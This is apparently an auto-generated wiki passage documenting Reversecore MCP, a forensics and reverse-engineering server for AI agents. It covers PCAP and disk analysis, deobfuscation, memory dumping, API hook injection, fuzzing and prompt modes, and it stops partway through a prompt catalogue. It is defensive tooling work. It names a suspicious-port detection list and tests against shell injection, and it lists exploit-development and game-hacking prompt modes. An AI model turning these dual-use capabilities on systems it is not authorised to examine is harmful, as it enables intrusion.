- `pcap_analyze(pcap_path, max_packets)`: Reads PCAP files via `scapy.all.rdpcap` and summarizes packet counts, protocols, and top talkers [reversecore_mcp/tools/forensics/network.py:189-200].
- `pcap_list_connections(pcap_path)`: Extracts transport-layer tuples and flags connections hitting suspicious ports (`_SUSPICIOUS_PORTS` containing ports like `4444`, `31337`, `6667`, etc.) [reversecore_mcp/tools/forensics/network.py:23-42].
- `pcap_extract_dns(pcap_path)`: Parses DNS query and response layers to compile unique domain indicators and potential DGA domains.

### TCP Stream Reassembly Algorithm
The core engine for stream extraction is `_reassemble_tcp_payloads`, which sorts packet payloads by TCP sequence number relative to an initial anchor sequence (`_TCP_SEQUENCE_MASK`) [reversecore_mcp/tools/forensics/network.py:53-83]. It tracks overlapping segments, retransmissions, conflicting payload bytes, and sequence gaps without filling gaps with fabricated data [reversecore_mcp/tools/forensics/network.py:58-61].

```mermaid
graph TD
    A["pcap_reconstruct_stream"] --> B["_reassemble_tcp_payloads"]
    B --> C["ExtractPayloadSegments"]
    C --> D["ComputeRelativeSequence"]
    D --> E["SortBySequenceAndIndex"]
    E --> F["DetectOverlapsAndGaps"]
    F --> G["BuildReassembledStream"]

    subgraph "Code Entity Space"
        A
        B
        C
        D
        E
        F
        G
    end
```
*Sources: [reversecore_mcp/tools/forensics/network.py:53-170]*

Sources: [reversecore_mcp/tools/forensics/network.py:1-170]

---

## 3.5.3 Sleuth Kit Disk and Filesystem Forensics

Disk forensics utilize system-installed Sleuth Kit binaries (`mmls`, `fls`, `icat`, `istat`) wrapped inside asynchronous subprocess execution managers [reversecore_mcp/tools/forensics/disk.py:1-6].

### Partition and File Enumeration
- `disk_list_partition(image_path)`: Invokes `mmls` to parse the partition table, starting sectors, and filesystem types from raw disk images (`.img`, `.raw`, `.dd`) [reversecore_mcp/tools/forensics/disk.py:43-56].
- `disk_list_files(image_path, directory, include_deleted, offset)`: Invokes `fls` with recursive (`-r`) and all/deleted (`-a`) flags to list directory contents and recover deleted inode references [reversecore_mcp/tools/forensics/disk.py:138-163].
- `disk_recover_deleted(image_path, inode, offset)`: Uses `icat` to extract specific file data streams corresponding to deleted metadata structures.
- `disk_hash_verify(image_path)`: Computes cryptographic hashes (MD5, SHA256) of disk images or extracted artifacts for chain-of-custody verification.

All paths pass through workspace validation (`validate_file_path`) to prevent path traversal outside configured sandbox boundaries [reversecore_mcp/tools/forensics/disk.py:57].

Sources: [reversecore_mcp/tools/forensics/disk.py:1-133]

---

## 3.5.4 Artifact Correlation, IoC Enrichment, and Timeline Generation

The artifact subsystem normalizes heterogeneous items gathered from memory, disk, and network tools into a standardized schema for threat hunting and reporting [reversecore_mcp/tools/forensics/artifact.py:1-6].

### Artifact Pipeline Workflow
1. **Collection (`artifact_collect`)**: Accepts raw dictionaries, assigns standard timestamps (`_parse_timestamp`), and tags them with categorical types from `ARTIFACT_TYPES` (e.g., `process`, `injection`, `network_conn`, `beacon`) [reversecore_mcp/tools/forensics/artifact.py:24-38, 151-179].
2. **IoC Correlation (`artifact_correlate_ioc`)**: Passes collected artifacts through `extract_iocs` from the malware analysis package to match IP addresses, domains, hashes, and patterns [reversecore_mcp/tools/forensics/artifact.py:19-20].
3. **YARA Rule Generation (`artifact_generate_yara`)**: Dynamically synthesizes custom YARA detection rules from unique strings and byte patterns found during analysis, using `_escape_yara_string` for safe literal encoding [reversecore_mcp/tools/forensics/artifact.py:43-66].
4. **Timeline Generation (`artifact_timeline`)**: Aggregates time-stamped events across all forensic sources, sorting them chronologically into a unified incident reconstruction timeline.
5. **Reporting (`artifact_report`)**: Exports structured markdown reports suitable for handoff bundles and case state storage.

Sources: [reversecore_mcp/tools/forensics/artifact.py:1-179]

---

# Page: Deobfuscation, Dynamic Analysis, and Source Auditing

# Deobfuscation, Dynamic Analysis, and Source Auditing

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [reversecore_mcp/core/extension_registry.py](reversecore_mcp/core/extension_registry.py)
- [reversecore_mcp/tools/analysis/emulation_tools.py](reversecore_mcp/tools/analysis/emulation_tools.py)
- [reversecore_mcp/tools/analysis/fuzzing_campaign.py](reversecore_mcp/tools/analysis/fuzzing_campaign.py)
- [reversecore_mcp/tools/analysis/source_auditor.py](reversecore_mcp/tools/analysis/source_auditor.py)
- [reversecore_mcp/tools/common/patch_explainer.py](reversecore_mcp/tools/common/patch_explainer.py)
- [reversecore_mcp/tools/deobfuscation/__init__.py](reversecore_mcp/tools/deobfuscation/__init__.py)
- [reversecore_mcp/tools/deobfuscation/api_hash_resolver.py](reversecore_mcp/tools/deobfuscation/api_hash_resolver.py)
- [reversecore_mcp/tools/deobfuscation/data/__init__.py](reversecore_mcp/tools/deobfuscation/data/__init__.py)
- [reversecore_mcp/tools/deobfuscation/data/hash_algorithms.py](reversecore_mcp/tools/deobfuscation/data/hash_algorithms.py)
- [reversecore_mcp/tools/deobfuscation/dead_code_eliminator.py](reversecore_mcp/tools/deobfuscation/dead_code_eliminator.py)
- [reversecore_mcp/tools/deobfuscation/deobfuscation_pipeline.py](reversecore_mcp/tools/deobfuscation/deobfuscation_pipeline.py)
- [reversecore_mcp/tools/deobfuscation/deobfuscation_tools.py](reversecore_mcp/tools/deobfuscation/deobfuscation_tools.py)
- [reversecore_mcp/tools/deobfuscation/string_decryptor.py](reversecore_mcp/tools/deobfuscation/string_decryptor.py)
- [reversecore_mcp/tools/dynamic/__init__.py](reversecore_mcp/tools/dynamic/__init__.py)
- [reversecore_mcp/tools/dynamic/network_capture.py](reversecore_mcp/tools/dynamic/network_capture.py)
- [reversecore_mcp/tools/dynamic/sandbox_tracer.py](reversecore_mcp/tools/dynamic/sandbox_tracer.py)
- [reversecore_mcp/tools/dynamic/seccomp_profiles.py](reversecore_mcp/tools/dynamic/seccomp_profiles.py)
- [scripts/demo_quickstart.py](scripts/demo_quickstart.py)
- [tests/unit/tools/analysis/test_emulation_tools.py](tests/unit/tools/analysis/test_emulation_tools.py)
- [tests/unit/tools/analysis/test_fuzzing_campaign.py](tests/unit/tools/analysis/test_fuzzing_campaign.py)
- [tests/unit/tools/analysis/test_source_auditor.py](tests/unit/tools/analysis/test_source_auditor.py)
- [tests/unit/tools/common/test_patch_explainer.py](tests/unit/tools/common/test_patch_explainer.py)
- [tests/unit/tools/deobfuscation/test_api_hash_resolver.py](tests/unit/tools/deobfuscation/test_api_hash_resolver.py)
- [tests/unit/tools/deobfuscation/test_dead_code_eliminator.py](tests/unit/tools/deobfuscation/test_dead_code_eliminator.py)
- [tests/unit/tools/deobfuscation/test_deobfuscation_pipeline.py](tests/unit/tools/deobfuscation/test_deobfuscation_pipeline.py)
- [tests/unit/tools/deobfuscation/test_string_decryptor.py](tests/unit/tools/deobfuscation/test_string_decryptor.py)
- [tests/unit/tools/dynamic/test_dynamic_tools.py](tests/unit/tools/dynamic/test_dynamic_tools.py)
- [tests/unit/tools/radare2/test_r2ghidra_tools.py](tests/unit/tools/radare2/test_r2ghidra_tools.py)

</details>



## Purpose and Scope
This section covers the specialized tool plugins and execution pipelines responsible for reverse engineering obfuscated binaries, observing runtime behavior through sandboxed tracing and memory analysis, performing static application security testing (SAST) on source or pseudo-C code, emulating CPU architectures, and orchestrating automated fuzzing campaigns. These capabilities are encapsulated within modular plugin classes (`DeobfuscationToolsPlugin`, `DynamicToolsPlugin`, and `SourceAuditorPlugin`) and individual orchestration modules inside the Reversecore MCP server architecture.

---

## 1. Deobfuscation Subsystem (`DeobfuscationToolsPlugin`)

The deobfuscation subsystem targets binaries protected by packing, string encryption, control flow flattening, opaque predicates, and API hashing. It relies on Radare2 session wrappers and ESIL (Evaluable Strings Intermediate Language) emulation to recover plaintext signatures and clean control flow graphs.

### Key Components & Data Flow
- **String Decryptor**: Recovers encrypted data segments and stack-constructed strings by tracking register/stack assignments across loops using ESIL simulation [tests/unit/tools/deobfuscation/test_string_decryptor.py:85-152]().
- **Dead Code Eliminator**: Identifies and strips opaque predicates (such as redundant zero-comparisons and conditional jumps based on fixed flags), dead basic blocks, and redundant unconditional jumps [tests/unit/tools/deobfuscation/test_dead_code_eliminator.py:56-110]().
- **API Hash Resolver**: Resolves dynamic API hashing routines (such as ROR13, CRC32, and custom arithmetic hashes) by comparing target hashes against pre-computed dictionaries of common Windows and Linux API function names.
- **Deobfuscation Pipeline**: Chains decryption, dead code elimination, and symbol reconstruction into a unified multi-pass workflow.

```mermaid
graph TD
    subgraph NaturalLanguageSpace ["Natural Language Space"]
        A["String Decryption Request"]
        B["Dead Code Elimination"]
        C["API Hash Resolution"]
    end

    subgraph CodeEntitySpace ["Code Entity Space"]
        D["DeobfuscationToolsPlugin.register()"]
        E["deobfuscate_strings()"]
        F["eliminate_dead_code()"]
        G["resolve_api_hash()"]
        H["run_deobfuscation_pipeline()"]
    end

    A -->|"Invokes tool"| E
    B -->|"Invokes tool"| F
    C -->|"Invokes tool"| G
    E --> H
    F --> H
    G --> H
    D -->|"Registers"| E
    D -->|"Registers"| F
    D -->|"Registers"| G

    classDef default fill:#fff,stroke:#333,stroke-width:2px;
    class A,B,C,D,E,F,G,H default;
```
*Diagram 1: Deobfuscation Subsystem Natural Language to Code Entity Mapping*

Sources: `reversecore_mcp/tools/deobfuscation/deobfuscation_tools.py`, `tests/unit/tools/deobfuscation/test_string_decryptor.py`, `tests/unit/tools/deobfuscation/test_dead_code_eliminator.py`

---

## 2. Dynamic Analysis Subsystem (`DynamicToolsPlugin`)

The dynamic analysis subsystem (`DynamicToolsPlugin`) provides safe, container- and OS-level execution tracing, process memory dumping, live network packet capturing, Seccomp containment profiling, and user-space API hooking [reversecore_mcp/tools/dynamic/__init__.py:1-49]().

### Core Tools
- **`trace_execution`**: Executes binaries under monitoring via `strace` and system namespaces, capturing stdout/stderr, exit codes, crash signals (SIGSEGV, SIGFPE, SIGILL), filesystem modifications, and Seccomp violations [reversecore_mcp/tools/dynamic/sandbox_tracer.py:86-126](). Workspace snapshots track created and modified files before and after execution [reversecore_mcp/tools/dynamic/sandbox_tracer.py:56-83]().
- **`dump_process_memory`**: Spawns a target process, pauses or attaches to its virtual memory space, dumps memory regions (filtering by permissions), calculates entropy and SHA-256 hashes, and prepares outputs for unpacking pipelines [tests/unit/tools/dynamic/test_dynamic_tools.py:106-122]().
- **`capture_network_traffic`**: Captures live ingress/egress network packets using Scapy, generating PCAP files and protocol breakdown summaries (TCP, UDP, DNS queries, suspicious flows) [tests/unit/tools/dynamic/test_dynamic_tools.py:149-182]().
- **`generate_seccomp_profile`**: Generates JSON Seccomp syscall filtering profiles (`strict`, `no_network`, `read_only`, `minimal_sandbox`) for Docker and systemd containers.
- **`generate_api_hook_library`**: Compiles and injects user-space API hook libraries to intercept calls to sensitive functions like `fopen`, `connect`, `system`, and `execve`.

```mermaid
graph TD
    subgraph NaturalLanguageSpace ["Natural Language Space"]
        A["Trace Binary Execution"]
        B["Dump Process Memory"]
        C["Capture Network PCAP"]
    end

    subgraph CodeEntitySpace ["Code Entity Space"]
        D["DynamicToolsPlugin.register()"]
        E["trace_execution()"]
        F["dump_process_memory()"]
        G["capture_network_traffic()"]
        H["generate_seccomp_profile()"]
    end

    A -->|"Executes"| E
    B -->|"Dumps"| F
    C -->|"Captures"| G
    E -->|"Applies policy"| H
    D -->|"Registers"| E
    D -->|"Registers"| F
    D -->|"Registers"| G
    D -->|"Registers"| H

    classDef default fill:#fff,stroke:#333,stroke-width:2px;
    class A,B,C,D,E,F,G,H default;
```
*Diagram 2: Dynamic Analysis Subsystem Natural Language to Code Entity Mapping*

Sources: `reversecore_mcp/tools/dynamic/__init__.py`, `reversecore_mcp/tools/dynamic/sandbox_tracer.py`, `tests/unit/tools/dynamic/test_dynamic_tools.py`

---

## 3. Source Code Auditing (`SourceAuditorPlugin`)

The source auditing subsystem provides Static Application Security Testing (SAST) capabilities via `audit_source_code` [reversecore_mcp/tools/analysis/source_auditor.py:33-40](). It accepts raw source files or decompiled pseudo-C code exported from Ghidra.

### Implementation Details
- **File Size Guard**: Restricts scanned files to a maximum size of 5 MB to prevent resource exhaustion [reversecore_mcp/tools/analysis/source_auditor.py:64-70]().
- **Language Inference**: Automatically infers source language (`c`, `cpp`, `python`, `go`, `javascript`, `java`, `rust`) from file extensions if not explicitly specified [reversecore_mcp/tools/analysis/source_auditor.py:82-95]().
- **Multi-Engine Scanning**:
  - Python files are processed by `PythonASTScanner` first, falling back to `RegexScanner` upon syntax errors [reversecore_mcp/tools/analysis/source_auditor.py:101-105]().
  - Non-Python files (C, C++, etc.) are processed using rule definitions from `rule_manager` combined with specialized C heuristic checkers (`_scan_c_index_bounds`, `_scan_c_stalled_loops`, `_scan_c_use_after_free`, `_scan_c_unchecked_pointer_dereference`, etc.) [reversecore_mcp/tools/analysis/source_auditor.py:98-115]().

Sources: `reversecore_mcp/tools/analysis/source_auditor.py`, `tests/unit/tools/analysis/test_source_auditor.py`

---

## 4. Emulation, Patch Explanation, and Fuzzing Campaigns

### Binary Emulation (`emulate_binary`)
Binary emulation is provided through the Qiling framework wrapper (`emulate_binary`), allowing cross-architecture emulation of PE, ELF, and Mach-O binaries [reversecore_mcp/tools/analysis/emulation_tools.py:107-141]().
- **Architecture Detection**: Uses LIEF and fallback magic header inspection to determine OS type (`windows`, `linux`, `macos`) and architecture (`x86_64`, `x86`, `arm64`, `arm`, `mips`, `riscv`) [reversecore_mcp/tools/analysis/emulation_tools.py:43-100]().
- **Resilience**: Protected by a circuit breaker decorator (`@circuit_breaker`) to isolate repeated emulation failures [reversecore_mcp/tools/analysis/emulation_tools.py:105]().

### Fuzzing Campaign Orchestrator (`run_fuzzing_campaign`)
The fuzzing orchestrator automates the pipeline from AFL++ execution to crash collection and triaging [reversecore_mcp/tools/analysis/fuzzing_campaign.py:1-10]().
- **Sandbox Alignment**: Aligns AFL++ memory limits with the active sandbox configuration (`sandbox_memory_limit`) while rejecting user-supplied arguments that attempt to override managed paths or limits [reversecore_mcp/tools/analysis/fuzzing_campaign.py:158-182]().
- **Streaming Deduplication**: Computes streaming SHA-256 digests (`_crash_signature`) in fixed-size chunks (64 KiB) across crash input files to deduplicate crashes without loading large payloads entirely into memory [reversecore_mcp/tools/analysis/fuzzing_campaign.py:79-101]().
- **Crash Collection**: Collects and sorts unique crash inputs from AFL++ output directories (`default/crashes` or flat structures) for subsequent triage [reversecore_mcp/tools/analysis/fuzzing_campaign.py:103-136]().

Sources: `reversecore_mcp/tools/analysis/emulation_tools.py`, `reversecore_mcp/tools/analysis/fuzzing_campaign.py`, `tests/unit/tools/analysis/test_fuzzing_campaign.py`

---

# Page: Common Tools — Workspace, Case State, Handoffs, and Planning

# Common Tools — Workspace, Case State, Handoffs, and Planning

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [resources/TOOLS.md](resources/TOOLS.md)
- [reversecore_mcp/core/case_state.py](reversecore_mcp/core/case_state.py)
- [reversecore_mcp/core/json_utils.py](reversecore_mcp/core/json_utils.py)
- [reversecore_mcp/core/priority_queue.py](reversecore_mcp/core/priority_queue.py)
- [reversecore_mcp/core/result.py](reversecore_mcp/core/result.py)
- [reversecore_mcp/tools/analysis/static_analysis.py](reversecore_mcp/tools/analysis/static_analysis.py)
- [reversecore_mcp/tools/common/assembler.py](reversecore_mcp/tools/common/assembler.py)
- [reversecore_mcp/tools/common/file_operations.py](reversecore_mcp/tools/common/file_operations.py)
- [reversecore_mcp/tools/common/priority_queue_tools.py](reversecore_mcp/tools/common/priority_queue_tools.py)
- [reversecore_mcp/tools/radare2/__init__.py](reversecore_mcp/tools/radare2/__init__.py)
- [reversecore_mcp/tools/radare2/radare2_mcp_tools.py](reversecore_mcp/tools/radare2/radare2_mcp_tools.py)
- [tests/unit/tools/common/test_assembler.py](tests/unit/tools/common/test_assembler.py)
- [tests/unit/tools/common/test_meta_tools.py](tests/unit/tools/common/test_meta_tools.py)

</details>



## Purpose and Scope

The `CommonToolsPlugin` and its associated infrastructure modules provide the foundational operational utilities for the Reversecore MCP server. These capabilities span workspace-scoped file ingestion, safe multi-directory access, sample integrity binding, machine-readable analysis case state management, evidence-driven priority queues, progressive disclosure meta-tools (`analyze_binary`, `triage_incident`, `investigate_vulnerability`), cross-architecture assembly (`assemble_instructions` via Keystone/Capstone), and server resource monitoring. 

This page details the implementation, data flow, security boundaries, and programmatic interfaces of these subsystems.

---

## 1. File Operations, Workspace Management, and Batch Scans

File handling within Reversecore MCP enforces strict workspace isolation and path traversal protection. The workspace layer manages the ingestion of external binaries, temporary artifacts, and output persistence.

### Key Functions and Architecture

- `run_file`: Identifies binary metadata and file types using the system `file` utility [reversecore_mcp/tools/common/file_operations.py:30-63]().
- `copy_to_workspace`: Copies accessible files from external locations (such as Claude Desktop, Cursor, or Windsurf upload directories) into the secure workspace directory [reversecore_mcp/tools/common/file_operations.py:66-196](). It validates that the source path falls within allowed read-only or upload prefixes and verifies file size limits (default 5GB cap).
- `scan_workspace`: Batch runs discovery operations across all files in the workspace.

```
+-------------------------------------------------------------------------+
|                  Natural Language Space (AI Client)                     |
|  "Copy my uploaded sample and check its file type and workspace scan."  |
+-------------------------------------------------------------------------+
                                     |
                                     v
+-------------------------------------------------------------------------+
|                      Code Entity Space                                  |
|                                                                         |
|  copy_to_workspace(source_path, destination_name)                       |
|         |                                                               |
|         +--> Path(source_path).expanduser().resolve()                   |
|         +--> validate_file_path(source) [Security Boundary]             |
|         +--> shutil.copy2(source, destination)                          |
|                                                                         |
|  run_file(file_path, timeout)                                           |
|         |                                                               |
|         +--> validate_file_path(file_path)                              |
|         +--> execute_subprocess_async(["file", str(validated_path)])    |
|                                                                         |
+-------------------------------------------------------------------------+
```

Sources: `reversecore_mcp/tools/common/file_operations.py:30-196]`, `reversecore_mcp/core/security.py`

---

## 2. Case State Tracking and Session Lifecycle

To survive context compaction in long-running AI agent sessions, Reversecore MCP provides machine-readable case state management in `reversecore_mcp/core/case_state.py`. Case states bind investigations to SHA-256 file integrity hashes, tracking phases, active hypotheses, inspection targets, and completed steps.

### Data Models and Lifecycle Phases

The analysis lifecycle transitions through structured phases defined in `AnalysisPhase`:

| Phase Name (`AnalysisPhase`) | Description |
|-----------------------------|-------------|
| `intake` | Sample acquisition, hashing, and initial metadata extraction. |
| `triage` | Quick scans, YARA matching, import/export enumeration, and anomaly checks. |
| `hypothesis_generation` | Formulation of behavior, capability, or attribution theories. |
| `deep_analysis` | Disassembly, decompilation, dynamic tracing, and vulnerability hunting. |
| `verification` | Proving or refuting hypotheses via execution, emulation, or fuzzing. |
| `reporting` | Compilation of findings, IOCs, MITRE mappings, and VEX/CSAF outputs. |
| `completed` | Investigation finalized and archived. |

Each case is backed by `SampleMetadata` containing cryptographic integrity records (`sha256`) and file metrics [reversecore_mcp/core/case_state.py:110-131](). Hypotheses (`AnalysisHypothesis`) track evidence levels and contradictions [reversecore_mcp/core/case_state.py:134-164](), while inspection targets (`AnalysisTarget`) represent prioritized queue items [reversecore_mcp/core/case_state.py:168-201]().

Sources: `reversecore_mcp/core/case_state.py:39-201]`

---

## 3. Evidence-Driven Priority Queue and Planning Tools

Investigation workflows utilize an evidence-driven priority queue to rank next-analysis tasks deterministically [reversecore_mcp/tools/common/priority_queue_tools.py:1-70]().

### Priority Queue Architecture

```
+-------------------------------------------------------------------------+
|                  Natural Language Space (AI Client)                     |
|  "What should I analyze next in case case_a1b2c3d4?"                    |
+-------------------------------------------------------------------------+
                                     |
                                     v
+-------------------------------------------------------------------------+
|                      Code Entity Space                                  |
|                                                                         |
|  plan_next_analysis_targets(case_id, limit, include_blocked)            |
|         |                                                               |
|         +--> get_case_state_manager()                                   |
|         +--> manager.plan_next_analysis(case_id, limit, ...)            |
|         +--> Ranks targets by TargetPriority (critical -> low)         |
|         +--> Evaluates blockers and evidence references                 |
|         +--> Generates recommended NextToolHint objects                 |
|                                                                         |
|  populate_case_queue_from_triage(case_id, triage_data, max_items)       |
|         |                                                               |
|         +--> Ingests static/dynamic findings dictionary                 |
|         +--> Extracts suspicious APIs, high-entropy sections, IOCs      |
|         +--> Adds new pending target leads to case queue                |
|                                                                         |
+-------------------------------------------------------------------------+
```

Sources: `reversecore_mcp/tools/common/priority_queue_tools.py:33-180]`, `reversecore_mcp/core/case_state.py:82-96]`

---

## 4. Meta-Tools (Progressive Disclosure Layer 1)

Meta-tools unify multi-step analytical workflows into single-invocation high-level primitives. These are implemented in `reversecore_mcp/tools/common/meta_tools.py`:

1. `analyze_binary`: Executes end-to-end binary profiling based on a specified goal (`general`, `malware`, `vuln`). It runs LIEF parsing [reversecore_mcp/tools/analysis/static_analysis.py](), string extraction, signature identification, and compiler detection, returning structured goal assessments and tool recommendations.
2. `triage_incident`: Inspects multi-source artifacts (PCAP captures, memory dumps, system logs) to extract anomalies and IoCs.
3. `investigate_vulnerability`: Performs vulnerability scoring, mitigation review, and crash log analysis (supporting AddressSanitizer traces and CWE mapping).

Sources: `tests/unit/tools/common/test_meta_tools.py:54-157]`

---

## 5. Assembler Engine (Keystone & Capstone Integration)

The assembler module (`reversecore_mcp/tools/common/assembler.py`) compiles assembly code into raw machine bytes and verifies correctness via disassembler cross-checks.

### Implementation Details

- **Keystone Integration**: `assemble_instructions` maps user-supplied architectures (`x86`, `arm`, `arm64`, `mips`, `sparc`, `ppc`, `systemz`) and operating modes (`16`, `32`, `64`, `thumb`, `v8`, big/little endian) to Keystone constants [reversecore_mcp/tools/common/assembler.py:104-189]().
- **Verification**: Successfully compiled byte arrays are decoded back using Capstone to provide verified instruction disassembly listings and instruction counts.
- **Graceful Fallbacks**: If Keystone or Capstone native bindings are unavailable, the module defines mock fallback constants and reports structured `KEYSTONE_NOT_AVAILABLE` errors [reversecore_mcp/tools/common/assembler.py:3-96](), [tests/unit/tools/common/test_assembler.py:158-164]().

Sources: `reversecore_mcp/tools/common/assembler.py:1-223]`, `tests/unit/tools/common/test_assembler.py:23-164]`

---

## 6. Server Monitoring and Metrics

Common infrastructure includes real-time telemetry and health diagnostics:
- `get_server_health`: Reports server uptime, active memory usage, and operational error rates [resources/TOOLS.md:81-82]().
- `get_tool_metrics`: Tracks per-tool invocation counts, execution durations, and failure rates via decorators (`@track_metrics`, `@log_execution`) [resources/TOOLS.md:82-83]().

Sources: `resources/TOOLS.md:81-83]`

---

# Page: Investigation Workflows and Analytical Engines

# Investigation Workflows and Analytical Engines

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.trivyignore](.trivyignore)
- [docs/user-guide/cross-source-incident-reconstruction.md](docs/user-guide/cross-source-incident-reconstruction.md)
- [reversecore_mcp/core/incident_reconstruction.py](reversecore_mcp/core/incident_reconstruction.py)
- [reversecore_mcp/prompts/__init__.py](reversecore_mcp/prompts/__init__.py)
- [reversecore_mcp/prompts/incident_reconstruction.py](reversecore_mcp/prompts/incident_reconstruction.py)
- [reversecore_mcp/setup.py](reversecore_mcp/setup.py)
- [tests/fixtures/incident_reconstruction/multi_source_incident.json](tests/fixtures/incident_reconstruction/multi_source_incident.json)
- [tests/unit/core/test_incident_reconstruction.py](tests/unit/core/test_incident_reconstruction.py)
- [tests/unit/prompts/test_adversarial_prompts.py](tests/unit/prompts/test_adversarial_prompts.py)

</details>



The purpose of this page is to provide a high-level overview of the higher-level analytical workflows and orchestration engines built on top of the modular tool plugins in Reversecore MCP. These engines compose primitive static, dynamic, network, and forensic capabilities into cohesive automated procedures—such as cross-source incident response, evidence-driven escalation, malware similarity triage, and adversarial prompt safety management.

For deep technical details, refer to the child pages:
- [Prompt System — Analysis Modes and Adversarial Safety](#4.1)
- [Cross-Source Incident Reconstruction](#4.2)
- [Evidence Escalation, Similarity Triage, and Security Regression](#4.3)

---

## Analytical Workflow Architecture

The analytical engines operate as an orchestration layer sitting between raw tool plugins (`reversecore_mcp/tools/`) and the Model Context Protocol server interface (`reversecore_mcp/core/server.py`). They translate high-level security objectives into structured sequences of tool calls, normalized data models, and markdown reporting dossiers.

```mermaid
graph TD
    subgraph "Natural Language Space"
        A["Prompt Request"] --> B["FastMCP Prompt Handler"]
    end

    subgraph "Code Entity Space"
        B --> C["reversecore_mcp/prompts/__init__.py"]
        C --> D["reversecore_mcp/core/incident_reconstruction.py"]
        C --> E["reversecore_mcp/prompts/common.py"]
        D --> F["EvidenceEntity / reconstruct_incident"]
    end

    Sources: reversecore_mcp/prompts/__init__.py:1-143, reversecore_mcp/core/incident_reconstruction.py:1-75
```

---

## 4.1. Prompt System — Analysis Modes and Adversarial Safety

Reversecore MCP registers over 34 specialized FastMCP prompts (`reversecore_mcp/prompts/__init__.py:49-84`) that guide AI agents through complex domain-specific workflows such as malware triage, CVE discovery, unpacking, and reverse engineering. The prompt registration architecture binds these modes to the FastMCP server instance via `register_prompts(mcp)` (`reversecore_mcp/prompts/__init__.py:87-143`).

To ensure enterprise-grade stability, the prompt system undergoes rigorous empirical adversarial testing (`tests/unit/prompts/test_adversarial_prompts.py:1-120`) against path traversal vectors, shell command injections, massive multi-kilobyte log payloads, and template injection strings.

For detailed analysis modes, prompt registration mechanics, and adversarial test coverage, see [Prompt System — Analysis Modes and Adversarial Safety](#4.1).

Sources: `reversecore_mcp/prompts/__init__.py:1-143`, `tests/unit/prompts/test_adversarial_prompts.py:1-120`

---

## 4.2. Cross-Source Incident Reconstruction

The Cross-Source Incident Reconstruction engine (`reversecore_mcp/core/incident_reconstruction.py:1-100`) unifies evidence extracted across disparate sources—binary files, active memory dumps, network PCAPs, and disk images. It defines normalized data models like `EvidenceEntity` and `CorrelatedEntity` (`reversecore_mcp/core/incident_reconstruction.py:53-140`) to maintain sacred source provenance without collapsing tool outputs.

The engine detects discrepancies (such as timestomping or path divergence) and constructs a chronologically ordered timeline separated into observed facts and inferred hypotheses [docs/user-guide/cross-source-incident-reconstruction.md:1-50].

```mermaid
graph TD
    subgraph "Evidence Inputs"
        I1["Binary Evidence"] --> N1["EvidenceEntity"]
        I2["Memory Dump"] --> N1
        I3["Network PCAP"] --> N1
        I4["Disk Image"] --> N1
    end

    subgraph "Core Entity Space"
        N1 --> E1["reconstruct_incident()"]
        E1 --> E2["CorrelatedEntity"]
        E1 --> E3["IncidentTimelineEvent"]
    end

    subgraph "Output"
        E2 --> O1["Markdown Dossier & IOCs"]
        E3 --> O1
    end

    Sources: reversecore_mcp/core/incident_reconstruction.py:53-150, docs/user-guide/cross-source-incident-reconstruction.md:1-50
```

For complete implementation details on multi-source correlation, confidence scoring, and discrepancy tracking, see [Cross-Source Incident Reconstruction](#4.2).

Sources: `reversecore_mcp/core/incident_reconstruction.py:1-174`, `docs/user-guide/cross-source-incident-reconstruction.md:1-50`

---

## 4.3. Evidence Escalation, Similarity Triage, and Security Regression

Higher-level analytical engines manage multi-stage investigation pipelines:
- **Evidence-Escalation Pipeline**: Progressively escalates analysis depth from static metadata scanning to structural inspection, taint propagation, symbolic execution, and dynamic sandbox verification.
- **Malware Family Similarity Triage**: Performs multi-signal fingerprinting and provenance-preserving code clustering across threat samples.
- **Security Regression Review Engine**: Compares release binaries or patches across versions to identify unintended security regressions or CVE re-introductions.

For detailed workflow specifications, state transitions, and scoring algorithms, see [Evidence Escalation, Similarity Triage, and Security Regression](#4.3).

Sources: `reversecore_mcp/prompts/__init__.py:1-48`, `reversecore_mcp/core/incident_reconstruction.py:1-50`

---

# Page: Prompt System — Analysis Modes and Adversarial Safety

# Prompt System — Analysis Modes and Adversarial Safety

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.trivyignore](.trivyignore)
- [ORIGINAL_REQUEST.md](ORIGINAL_REQUEST.md)
- [docs/user-guide/cross-source-incident-reconstruction.md](docs/user-guide/cross-source-incident-reconstruction.md)
- [reversecore_mcp/core/incident_reconstruction.py](reversecore_mcp/core/incident_reconstruction.py)
- [reversecore_mcp/prompts/__init__.py](reversecore_mcp/prompts/__init__.py)
- [reversecore_mcp/prompts/cve_research.py](reversecore_mcp/prompts/cve_research.py)
- [reversecore_mcp/prompts/game.py](reversecore_mcp/prompts/game.py)
- [reversecore_mcp/prompts/incident_reconstruction.py](reversecore_mcp/prompts/incident_reconstruction.py)
- [reversecore_mcp/prompts/malware.py](reversecore_mcp/prompts/malware.py)
- [reversecore_mcp/prompts/report.py](reversecore_mcp/prompts/report.py)
- [reversecore_mcp/prompts/security.py](reversecore_mcp/prompts/security.py)
- [reversecore_mcp/setup.py](reversecore_mcp/setup.py)
- [tests/fixtures/incident_reconstruction/multi_source_incident.json](tests/fixtures/incident_reconstruction/multi_source_incident.json)
- [tests/unit/core/test_incident_reconstruction.py](tests/unit/core/test_incident_reconstruction.py)
- [tests/unit/prompts/test_adversarial_prompts.py](tests/unit/prompts/test_adversarial_prompts.py)

</details>



## Purpose and Scope
This page covers the prompt system architecture of the Reversecore MCP server (`reversecore_mcp/prompts/`), detailing the registration of over 34 specialized analysis modes (including malware triage, vulnerability research, incident reconstruction, deobfuscation, exploit development, and game hacking). It examines the underlying FastMCP prompt integration, evidence-based epistemological rules (`[OBSERVED]`, `[INFERRED]`, `[POSSIBLE]`), and empirical adversarial testing against path traversal, shell injection, format string breakouts, template syntax injection, and massive payloads.

---

## 1. Prompt Registration Architecture and Catalog
The Reversecore MCP prompt subsystem bridges natural language client requests with structured, multi-step forensic workflows. All prompts are aggregated and registered to the FastMCP server instance via the `register_prompts` function defined in `[reversecore_mcp/prompts/__init__.py:87-142]()`.

The 34+ registered prompt modes span seven distinct security domains:
